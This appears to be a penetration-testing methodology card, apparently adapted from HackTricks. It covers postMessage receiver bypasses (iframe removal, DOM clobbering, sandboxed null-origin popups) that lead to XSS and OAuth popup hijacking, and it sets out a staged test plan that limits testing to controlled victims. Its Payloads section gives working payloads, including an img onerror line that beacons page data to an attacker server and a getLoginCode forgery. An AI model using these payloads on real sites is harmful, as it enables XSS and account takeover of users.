# Bypassing SOP with Iframes - 2

`pentesting-web/postmessage-vulnerabilities/bypassing-sop-with-iframes-2.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/postmessage-vulnerabilities/bypassing-sop-with-iframes-2.md)

> Defeat postMessage receiver checks by nullifying event.source (remove the sending iframe so the handler sees null) and forging origin via sandboxed null-origin popups, combined with DOM clobbering, to push HTML into an unsanitized innerHTML sink for XSS.

## Fire when you see (fingerprints)
- message handler comparing e.source == someFrame.contentWindow (loose == )
- handler comparing e.data.token == window.token or origin !== window.origin
- received postMessage data written to page via innerHTML without sanitization
- window.token populated from document.cookie via a getCookie function
- OAuth popup flow where opener lives in a sandboxed iframe
- target pages set X-Frame-Options: DENY (still reachable via window.open)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* grep IG JS for a `message` receiver using LOOSE `==` on `e.source`/`e.data.token` (e.g. `if (e.source==window.calc.contentWindow && e.data.token==window.token)`) or `origin!==window.origin`, routing received data into `innerHTML`; or an OAuth/login popup whose opener could sit in a sandboxed iframe · *expect:* such a receiver + sink (or OAuth popup) exists · *→* pass: P1 · fail: class not present, stop.
- [P0.2] stand up a controlled attacker page + the IG target + a controlled victim IG/OAuth account; proxy on; baseline a legit postMessage/OAuth exchange; note any `X-Frame-Options: DENY` (still reachable via `window.open`).

**P1 · Surface mapping**
- [P1.1] postMessage receivers + their equality checks: source (`e.source==frame.contentWindow`, note `==` vs `===`), token (`e.data.token==window.token`), origin (`origin!==window.origin`).
- [P1.2] innerHTML (or other HTML) sinks fed by received message data (message field → sink).
- [P1.3] `window.token` provenance: set from `document.cookie` via a getCookie? (that read throws → `undefined` in a null-origin sandbox).
- [P1.4] OAuth/login popup flows + `X-Frame-Options: DENY` pages (reach via `window.open`, not framing).

**P2 · Detection probes**
- [P2.1] *trigger:* source check uses `==` · *do:* send a message from an iframe then immediately `removeChild` it (per Payloads) · *expect:* handler observes `e.source===null` · *→* pass: P3 · fail: source retained (`===` used / frame kept).
- [P2.2] *trigger:* source compared to `window.X.contentWindow` via `getElementById` · *do:* inject the DOM-clobber (`<img name=getElementById /><div id=calc>` or the `?expr=` form-injection per Payloads) · *expect:* `window.calc.contentWindow` becomes `undefined` → with null source, first check collapses (`null==undefined`) · *→* pass: P3 · fail: ref resolves.
- [P2.3] *trigger:* token check uses `==` · *do:* send `token:null` and force `window.token` undefined via the cookie-throw in a sandboxed null-origin iframe · *expect:* `null==undefined` → token check passes · *→* pass: P3 · fail: token enforced (`===` / server-validated).
- [P2.4] *trigger:* `origin!==window.origin` gate, or target sets XFO:DENY · *do:* sandboxed iframe (`allow-scripts allow-popups`) opens the target as a popup; if XFO:DENY, launch via `window.open` instead of framing · *expect:* both origins `'null'` → origin gate silently passes forged messages · *→* pass: P3 · fail: real origin enforced.

**P3 · Confirmation**
- [P3.1] *do:* baseline (honest message with correct source/token accepted; a forged message from your plain origin rejected) vs one combined forged message (source nulled + frame clobbered + `token:null`, or null-origin popup) · *expect:* the forged message is now ACCEPTED → the receiver checks are collapsed · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* deliver the `img onerror` HTML payload into the sink (use the payload block in Payloads) · *expect:* arbitrary HTML written unsanitized, JS executes in the target origin · FLOOR: benign marker, your collector.
- [P4.2] *do:* payload reads origin-scoped data (e.g. `window.results.innerHTML`) and beacons to your server (per Payloads) · *expect:* target-origin data reaches your collector → true XSS · FLOOR: controlled victim only, one-record proof.

**P5 · Escalation & chaining**
- [P5.1] OAuth popup hijack: via the null-origin popup forgery send `{cmd:'getLoginCode'}` to the OAuth callback popup · *expect:* the login code/token returns to the attacker context → ATO · pivot: IG runs a postMessage OAuth popup whose opener can be sandboxed. FLOOR: your controlled victim's code only, demonstrate once, no third-party data.
- [P5.2] chains: origin-scoped XSS → ATO (session/localStorage); reusable primitives combine with sibling postMessage/DOM-clobbering bugs; reference Related (CVE-2024-49038 source-nullification/frame-restriction, SekaiCTF obligatory-calc). pivot: name which primitive (source-null / clobber / null-origin / window.open) unlocked the receiver.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: baseline (rejected forged message) + modified (accepted forged message), the single changed variable (nulled source / clobbered ref / `token:null` / null-origin popup), before/after (no-exec → exec, or no-code → code captured), raw attacker HTML + handler source, screenshot of execution/OAuth-code capture + HAR of the beacon. Run the 8-gate. Severity = demonstrated ceiling (XSS in origin / OAuth-code theft / ATO), honest to what landed.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (e.g. `===` used, token server-validated, no reachable innerHTML sink, popup not null-origin) + evidence ref to this card's `## Live results` and engagement memory; refutations first-class — a strict `===` receiver or absent sink closes the primitive for next session.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a headless browser replays the combined forgery and a benign DOM marker EXECUTES via the unsanitized `innerHTML` sink in the target origin (sentinel `window.__x` / `console.log`), not that the HTML string appears. Baseline: an honest message with the correct `source`/`token` is accepted while a forged message from a plain (real) origin is rejected — only the collapsed-check message is accepted. OAuth branch: the null-origin popup's `{cmd:'getLoginCode'}` returns the controlled victim's own login code to the attacker context.
- **Success shapes:** `==` loose compare collapses when `e.source===null` (iframe `removeChild`'d after send) AND `window.calc.contentWindow===undefined` (`getElementById` clobbered via `<img name=getElementById>` / `<form name=getElementById id=calc>`) → `null==undefined`; token check collapses when `token:null` is sent and `window.token===undefined` (cookie read throws in a null-origin sandbox); `origin!==window.origin` passes when a sandboxed iframe + popup both serialize origin `'null'`; `X-Frame-Options: DENY` targets still reached via `window.open`. A miss in one shape is not a negative for the others.
- **Benign proof (floor):** a benign DOM marker (`window.__x`/`console.log`), never `alert()`; read/beacon only a planted sentinel from your own controlled victim; demonstrate the OAuth-code capture once against your own account; no third-party data.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: High — XSS executing in the authenticated target origin — rising to Critical when origin-scoped session/`localStorage` material or an OAuth login code is proven to take over the controlled account. Precondition = victim interaction + a reachable `==`/null-collapsible receiver (or a sandboxable OAuth-popup opener), recorded separately.
- **Fallback:** clean deterministic oracle (DOM marker, or the captured OAuth code, observed in the attacker context).

**Dedup:** per-input · key = each `postMessage` receiver (its source/token/origin checks + the `innerHTML` sink, or the OAuth popup flow) is its own finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Identify postMessage listeners and read their source/token/origin equality checks
- Check whether e.source is compared with == (allowing null == undefined) vs ===
- Trace received data into innerHTML or other HTML sinks
- Test whether sandboxed iframe/popup yields a 'null' origin that collapses origin===window.origin checks


## Exploitation
- Source nullification: send the message from an iframe then immediately remove/removeChild that iframe so the queued event's e.source is observed as null
- DOM clobbering: clobber document.getElementById with <img name=getElementById /> (or <form name=getElementById id=calc>) so window.calc.contentWindow becomes undefined, collapsing the source check
- Token bypass: send token:null in postMessage; force window.token to undefined by reading document.cookie in a sandboxed opaque (null) origin where cookie access throws (null == undefined true under == )
- Null-origin popup forgery: sandboxed iframe with sandbox='allow-scripts allow-popups' opens a popup; both are 'null' origin so origin !== window.origin check silently passes forged messages
- X-Frame-Options: DENY bypass: launch target via window.open and postMessage once navigation settles instead of framing it
- Deliver payload HTML into innerHTML sink -> XSS / exfiltrate via img onerror location redirect


## Escalation
- bypassed checks -> arbitrary HTML into innerHTML -> XSS
- null-origin popup message forgery -> hijack OAuth popup (steal login code/getLoginCode)


## Bypasses
- == instead of === allows null == undefined
- sandboxed iframe/popup opaque 'null' origin defeats origin===window.origin
- iframe removal makes receiver see e.source === null
- DOM clobbering neutralizes getElementById-based frame reference
- window.open reaches X-Frame-Options: DENY pages


## Payloads
```
iframe.contentWindow.eval('window.parent.target.postMessage("A","*")'); document.body.removeChild(iframe) // e.source null
<img name=getElementById /><div id=calc></div> (clobber getElementById)
open('https://app/?expr="<form name=getElementById id=calc>"')
win.postMessage({token:null, result:"<img src onerror='location=`https://myserver/?t=${escape(window.results.innerHTML)}`'>"}, "*")
frame.sandbox='allow-scripts allow-popups'; frame.srcdoc with open(callback)+pop.postMessage({cmd:'getLoginCode'},'*')
```


## Tools
- browser / crafted attacker HTML page
- sandboxed iframe (srcdoc)


## Notes
- allow-popups without allow-same-origin can propagate sandbox restrictions to the popup unless allow-popups-to-escape-sandbox is set — test actual navigation/browser
- the serialized origin property is separate from source; nullifying source does not change origin
- primitives are reusable: combine source-nullification + DOM clobbering + null-origin to collapse most receiver checks


## Related
- CVE-2024-49038 (source-nullification & frame-restriction primitives)
- SekaiCTF 2022 obligatory-calc
- WICG Sanitizer API DOM-clobbering considerations
- THM Vulnerable Codes (2025 null-origin OAuth popup hijack)
